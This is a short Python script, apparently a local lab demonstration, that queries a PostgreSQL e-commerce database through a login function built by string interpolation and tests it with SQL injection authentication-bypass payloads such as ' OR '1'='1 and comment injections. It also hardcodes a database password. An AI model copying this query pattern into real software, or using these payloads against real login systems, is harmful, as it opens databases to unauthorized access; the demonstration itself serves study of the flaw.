import psycopg2

conn = psycopg2.connect(
    dbname="ecommerce_db",
    user="postgres",
    password="Peanut_27",
    host="localhost",
    port="5432"
)
cur = conn.cursor()

def vulnerable_login(username, password):
    query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
    print("\nExecuting:", query)
    cur.execute(query)
    results = cur.fetchall()
    print("Result:", results)
    return results

print("=== Test 1: Normal login ===")
vulnerable_login("mstephenson", "pass123")

print("\n=== Test 2: SQLi - Auth bypass ===")
vulnerable_login("' OR '1'='1", "anything")

print("\n=== Test 3: SQLi - Comment injection ===")
vulnerable_login("nonexistent' -- ", "x")


print("\n=== Test 4: SQLi - Auth bypass (comment out password check) ===")
vulnerable_login("' OR '1'='1' -- ", "anything")

print("\n=== Test 5: SQLi - Bypass using known username ===")
vulnerable_login("mstephenson' -- ", "x")